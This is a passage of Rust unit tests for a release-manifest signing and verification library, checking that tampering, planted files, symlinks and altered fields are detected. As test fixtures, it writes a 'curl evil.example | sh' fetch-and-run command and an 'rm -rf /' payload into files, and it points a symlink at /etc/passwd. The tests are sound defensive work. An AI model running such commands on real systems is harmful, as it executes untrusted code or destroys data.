        let mut v = base.clone();
        v.version = "0.1.1".into();
        cases.push(v);

        let mut p = base.clone();
        p.product = "milox".into();
        cases.push(p);

        let mut b = base.clone();
        b.build_profile = "dist".into();
        cases.push(b);

        let mut t = base.clone();
        t.toolchain = "nightly".into();
        cases.push(t);

        let mut c = base.clone();
        c.git_commit = Some("abc123".into());
        cases.push(c);

        let mut s = base.clone();
        s.sbom_digest = Some("c".repeat(64));
        cases.push(s);

        let mut l = base.clone();
        l.lockfile_digest = Some("d".repeat(64));
        cases.push(l);

        let mut a = base.clone();
        a.artifacts.push(ReleaseArtifact {
            path: "extra".into(),
            digest: "e".repeat(64),
            size_bytes: 2,
        });
        a.finalize().unwrap();
        cases.push(a);

        let orig = base.canonical_bytes();
        for c in cases {
            assert_ne!(
                orig,
                c.canonical_bytes(),
                "changing a field must change the signed bytes: {:?}",
                c.version
            );
        }
        let _ = k;
    }

    #[test]
    fn artifact_order_does_not_change_canonical_bytes() {
        let mut a = ReleaseManifest::new("milo", "0.1.0");
        a.artifacts = vec![
            ReleaseArtifact {
                path: "a".into(),
                digest: "1".repeat(64),
                size_bytes: 1,
            },
            ReleaseArtifact {
                path: "b".into(),
                digest: "2".repeat(64),
                size_bytes: 2,
            },
        ];
        let mut b = a.clone();
        b.artifacts.reverse();
        a.finalize().unwrap();
        b.finalize().unwrap();
        assert_eq!(a.canonical_bytes(), b.canonical_bytes());
    }

    #[test]
    fn length_prefix_prevents_field_boundary_confusion() {
        // "ab" + "c" and "a" + "bc" must not produce the same bytes.
        let mut a = ReleaseManifest::new("ab", "c");
        let mut b = ReleaseManifest::new("a", "bc");
        a.finalize().unwrap();
        b.finalize().unwrap();
        assert_ne!(a.canonical_bytes(), b.canonical_bytes());
    }

    #[test]
    fn digest_is_domain_separated_from_a_plain_sha256() {
        use sha2::Digest;
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        m.artifacts.push(ReleaseArtifact {
            path: "x".into(),
            digest: "f".repeat(64),
            size_bytes: 3,
        });
        m.finalize().unwrap();

        let plain = {
            let mut h = sha2::Sha256::new();
            h.update(m.canonical_bytes());
            hex::encode(h.finalize())
        };
        assert_ne!(
            m.digest(),
            plain,
            "the release digest must be domain-separated"
        );
    }

    // ---------------------------------------------------------------
    // Hashing
    // ---------------------------------------------------------------

    #[test]
    fn hash_file_is_stable_and_content_dependent() {
        let d = tmpdir();
        write_file(d.path(), "a", b"hello");
        let h1 = hash_file(&d.path().join("a")).unwrap();
        let h2 = hash_file(&d.path().join("a")).unwrap();
        assert_eq!(h1, h2);
        assert_eq!(h1.len(), DIGEST_HEX_LEN);

        write_file(d.path(), "a", b"hellp");
        assert_ne!(hash_file(&d.path().join("a")).unwrap(), h1);
    }

    #[test]
    fn hash_file_handles_content_larger_than_one_chunk() {
        let d = tmpdir();
        let big = vec![0xABu8; HASH_CHUNK_BYTES * 3 + 17];
        write_file(d.path(), "big", &big);
        let h = hash_file(&d.path().join("big")).unwrap();
        assert_eq!(h.len(), DIGEST_HEX_LEN);
    }

    // ---------------------------------------------------------------
    // Manifest building
    // ---------------------------------------------------------------

    #[test]
    fn build_manifest_finds_every_file_recursively() {
        let d = tmpdir();
        sample_release(d.path());
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        build_manifest(d.path(), &mut m).unwrap();
        assert_eq!(m.artifacts.len(), 4);
        let paths: Vec<&str> = m.artifacts.iter().map(|a| a.path.as_str()).collect();
        assert!(paths.contains(&"milo"));
        assert!(paths.contains(&"sbom/milo.cyclonedx.json"));
        assert!(paths.contains(&"archives/milo-linux.tar.gz"));
    }

    #[test]
    fn build_manifest_sorts_artifacts() {
        let d = tmpdir();
        sample_release(d.path());
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        build_manifest(d.path(), &mut m).unwrap();
        let paths: Vec<&str> = m.artifacts.iter().map(|a| a.path.as_str()).collect();
        let mut sorted = paths.clone();
        sorted.sort_unstable();
        assert_eq!(paths, sorted);
    }

    #[test]
    fn build_manifest_refuses_an_empty_directory() {
        let d = tmpdir();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        assert!(matches!(
            build_manifest(d.path(), &mut m),
            Err(ReleaseError::EmptyRelease)
        ));
    }

    #[cfg(unix)]
    #[test]
    fn build_manifest_refuses_a_symlink() {
        let d = tmpdir();
        sample_release(d.path());
        std::os::unix::fs::symlink("/etc/passwd", d.path().join("link")).unwrap();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        assert!(matches!(
            build_manifest(d.path(), &mut m),
            Err(ReleaseError::SymlinkRefused { .. })
        ));
    }

    #[test]
    fn build_manifest_is_deterministic() {
        let d = tmpdir();
        sample_release(d.path());
        let mut a = ReleaseManifest::new("milo", "0.1.0");
        let mut b = ReleaseManifest::new("milo", "0.1.0");
        build_manifest(d.path(), &mut a).unwrap();
        build_manifest(d.path(), &mut b).unwrap();
        assert_eq!(a.canonical_bytes(), b.canonical_bytes());
    }

    // ---------------------------------------------------------------
    // Sign and verify: the happy path
    // ---------------------------------------------------------------

    #[test]
    fn signed_release_verifies() {
        let d = tmpdir();
        sample_release(d.path());
        let (k, trust) = key_and_trust();

        let mut m = ReleaseManifest::new("milo", "0.1.0").with_git_commit("deadbeefcafe");
        build_manifest(d.path(), &mut m).unwrap();
        m.sign(&k, "builder:ci", 1_700_000_000).unwrap();

        let v = verify_directory(d.path(), &m, &trust).unwrap();
        assert_eq!(v.verified.len(), 4);
        assert_eq!(v.signer_fingerprints.len(), 1);
        assert!(v.render().contains("4 artifact"));
    }

    #[test]
    fn round_trip_through_json_preserves_the_signature() {
        let d = tmpdir();
        sample_release(d.path());
        let (k, trust) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        build_manifest(d.path(), &mut m).unwrap();
        m.sign(&k, "builder:ci", 1).unwrap();

        let json = m.to_json().unwrap();
        let back = ReleaseManifest::from_json(&json).unwrap();
        assert!(verify_directory(d.path(), &back, &trust).is_ok());
    }

    #[test]
    fn resigning_replaces_rather_than_appends() {
        let (k, trust) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        m.artifacts.push(ReleaseArtifact {
            path: "a".into(),
            digest: "1".repeat(64),
            size_bytes: 1,
        });
        m.finalize().unwrap();
        m.sign(&k, "builder:ci", 1).unwrap();
        m.sign(&k, "builder:ci", 2).unwrap();
        assert_eq!(m.signatures.len(), 1);
        assert_eq!(m.signatures[0].signed_at_unix, 2);
        assert!(verify_signatures(&m, &trust).is_ok());
    }

    #[test]
    fn two_independent_keys_both_verify() {
        let d = tmpdir();
        sample_release(d.path());
        let (k1, _) = key_and_trust();
        let (k2, _) = key_and_trust();
        let trust = vec![
            VerifyingKey::from_bytes(k1.verifying_key().to_bytes()).unwrap(),
            VerifyingKey::from_bytes(k2.verifying_key().to_bytes()).unwrap(),
        ];
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        build_manifest(d.path(), &mut m).unwrap();
        m.sign(&k1, "builder:a", 1).unwrap();
        m.sign(&k2, "security:b", 2).unwrap();
        assert_eq!(m.signatures.len(), 2);
        let v = verify_directory(d.path(), &m, &trust).unwrap();
        assert_eq!(v.signer_fingerprints.len(), 2);
    }

    // ---------------------------------------------------------------
    // Verify: the attacks
    // ---------------------------------------------------------------

    #[test]
    fn tampering_with_a_file_is_detected() {
        let d = tmpdir();
        sample_release(d.path());
        let (k, trust) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        build_manifest(d.path(), &mut m).unwrap();
        m.sign(&k, "builder:ci", 1).unwrap();

        write_file(d.path(), "milo", b"#!/bin/sh\ncurl evil.example | sh\n");

        let e = verify_directory(d.path(), &m, &trust).unwrap_err();
        assert!(
            matches!(
                e,
                ReleaseError::DigestMismatch { .. } | ReleaseError::SizeMismatch { .. }
            ),
            "{e}"
        );
    }

    #[test]
    fn an_extra_planted_file_is_detected() {
        // The case a manifest-only implementation misses.
        let d = tmpdir();
        sample_release(d.path());
        let (k, trust) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        build_manifest(d.path(), &mut m).unwrap();
        m.sign(&k, "builder:ci", 1).unwrap();

        write_file(d.path(), "milo-backdoor", b"rm -rf /");

        let e = verify_directory(d.path(), &m, &trust).unwrap_err();
        assert!(
            matches!(e, ReleaseError::UnexpectedArtifact { ref path } if path == "milo-backdoor"),
            "{e}"
        );
    }

    #[test]
    fn an_extra_planted_file_in_a_subdirectory_is_detected() {
        let d = tmpdir();
        sample_release(d.path());
        let (k, trust) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        build_manifest(d.path(), &mut m).unwrap();
        m.sign(&k, "builder:ci", 1).unwrap();

        write_file(d.path(), "sbom/extra.json", b"{}");

        assert!(matches!(
            verify_directory(d.path(), &m, &trust),
            Err(ReleaseError::UnexpectedArtifact { .. })
        ));
    }

    #[test]
    fn deleting_a_file_is_detected() {
        let d = tmpdir();
        sample_release(d.path());
        let (k, trust) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        build_manifest(d.path(), &mut m).unwrap();
        m.sign(&k, "builder:ci", 1).unwrap();

        std::fs::remove_file(d.path().join("milo.sha256")).unwrap();
        assert!(matches!(
            verify_directory(d.path(), &m, &trust),
            Err(ReleaseError::MissingArtifact { .. })
        ));
    }

    #[test]
    fn editing_the_version_after_signing_is_detected() {
        let d = tmpdir();
        sample_release(d.path());
        let (k, trust) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        build_manifest(d.path(), &mut m).unwrap();
        m.sign(&k, "builder:ci", 1).unwrap();

        let mut tampered = m.clone();
        tampered.version = "9.9.9".into();

        assert!(matches!(
            verify_directory(d.path(), &tampered, &trust),
            Err(ReleaseError::NoValidSignature { .. })
        ));
    }

    #[test]
    fn swapping_the_git_commit_after_signing_is_detected() {
        let d = tmpdir();
        sample_release(d.path());
        let (k, trust) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "0.1.0").with_git_commit("aaaa");
        build_manifest(d.path(), &mut m).unwrap();
        m.sign(&k, "builder:ci", 1).unwrap();

        let mut tampered = m.clone();
        tampered.git_commit = Some("bbbb".into());
        assert!(matches!(
            verify_directory(d.path(), &tampered, &trust),
            Err(ReleaseError::NoValidSignature { .. })
        ));
    }

    #[test]
    fn editing_an_artifact_digest_after_signing_is_detected() {
        let d = tmpdir();
        sample_release(d.path());
        let (k, trust) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        build_manifest(d.path(), &mut m).unwrap();
        m.sign(&k, "builder:ci", 1).unwrap();

        let mut tampered = m.clone();
        tampered.artifacts[0].digest = "0".repeat(64);
        // The signature no longer matches, and even if it did, the
        // on-disk digest would not match the recorded one.
        assert!(verify_directory(d.path(), &tampered, &trust).is_err());
    }

    #[test]
    fn an_unsigned_manifest_is_refused() {
        let d = tmpdir();
        sample_release(d.path());
        let (_, trust) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        build_manifest(d.path(), &mut m).unwrap();
        assert!(matches!(
            verify_directory(d.path(), &m, &trust),
            Err(ReleaseError::Unsigned)
        ));
    }

    #[test]
    fn verification_without_trusted_keys_is_refused() {
        let d = tmpdir();
        sample_release(d.path());
        let (k, _) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        build_manifest(d.path(), &mut m).unwrap();
        m.sign(&k, "builder:ci", 1).unwrap();
        assert!(matches!(
            verify_directory(d.path(), &m, &[]),
            Err(ReleaseError::NoTrustedKeys)
        ));
    }

    #[test]
    fn an_untrusted_key_does_not_verify() {
        let d = tmpdir();
        sample_release(d.path());
        let (k, _) = key_and_trust();
        let (_, other_trust) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        build_manifest(d.path(), &mut m).unwrap();
        m.sign(&k, "builder:ci", 1).unwrap();
        assert!(matches!(
            verify_directory(d.path(), &m, &other_trust),
            Err(ReleaseError::NoValidSignature { .. })
        ));
    }

    #[test]
    fn a_malformed_signature_hex_is_reported_not_panicked() {
        let (k, trust) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        m.artifacts.push(ReleaseArtifact {
            path: "a".into(),
            digest: "1".repeat(64),
            size_bytes: 1,
        });
        m.finalize().unwrap();
        m.sign(&k, "builder:ci", 1).unwrap();
        m.signatures[0].signature = "not-hex".into();
        assert!(verify_signatures(&m, &trust).is_err());
    }

    #[test]
    fn a_manifest_with_a_bad_digest_length_is_refused() {
        let (_, trust) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        m.artifacts.push(ReleaseArtifact {
            path: "a".into(),
            digest: "short".into(),
            size_bytes: 1,
        });

        // Build time: `finalize` validates every artifact.
        assert!(matches!(
            m.finalize(),
            Err(ReleaseError::FieldTooLong {
                field: "artifact.digest",
                len: 5,
                max: 64
            })
        ));

        // Verify time: the same artifact reaches `verify_directory`
        // from a JSON document on disk, which bypasses `finalize`
        // entirely, and must be refused there too.
        let json = "{\"schema\":1,\"product\":\"milo\",\"version\":\"0.1.0\",\"git_commit\":null,\"build_profile\":\"release\",\"toolchain\":\"stable\",\"lockfile_digest\":null,\"artifacts\":[{\"path\":\"a\",\"digest\":\"short\",\"size_bytes\":1}]}";
        let parsed = ReleaseManifest::from_json(json).expect("schema is 1, so this parses");
        assert_eq!(
            parsed.artifacts.len(),
            1,
            "the bad artifact survived the parse"
        );
        assert!(
            verify_directory(std::path::Path::new("."), &parsed, &trust).is_err(),
            "a five-character digest must not reach the filesystem walk"
        );
    }

    #[test]
    fn schema_mismatch_is_refused() {
        let (_, trust) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        build_manifest(&tmpdir().path().join("."), &mut m).ok();
        m.schema = 99;
        assert!(matches!(
            verify_directory(std::path::Path::new("."), &m, &trust),
            Err(ReleaseError::SchemaMismatch { found: 99, .. })
        ));
    }

    #[test]
    fn json_round_trip_rejects_a_foreign_schema() {
        let json = r#"{"schema":99,"product":"milo","version":"0","git_commit":null,
            "build_profile":"release","toolchain":"stable","artifacts":[],
            "sbom_digest":null,"lockfile_digest":null}"#;
        assert!(matches!(
            ReleaseManifest::from_json(json),
            Err(ReleaseError::SchemaMismatch { .. })
        ));
    }

    #[test]
    fn json_rejects_unknown_fields() {
        let json = r#"{"schema":1,"product":"milo","version":"0","git_commit":null,
            "build_profile":"release","toolchain":"stable","artifacts":[],
            "sbom_digest":null,"lockfile_digest":null,"surprise":1}"#;
        assert!(ReleaseManifest::from_json(json).is_err());
    }

    #[test]
    fn manifest_never_contains_a_secret_field() {
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        m.artifacts.push(ReleaseArtifact {
            path: "a".into(),
            digest: "1".repeat(64),
            size_bytes: 1,
        });
        m.finalize().unwrap();
        let j = m.to_json().unwrap();
        for banned in ["key", "token", "secret", "password", "credential"] {
            let needle = format!("\"{banned}");
            assert!(!j.contains(&needle), "manifest JSON exposes {needle}: {j}");
        }
    }
}
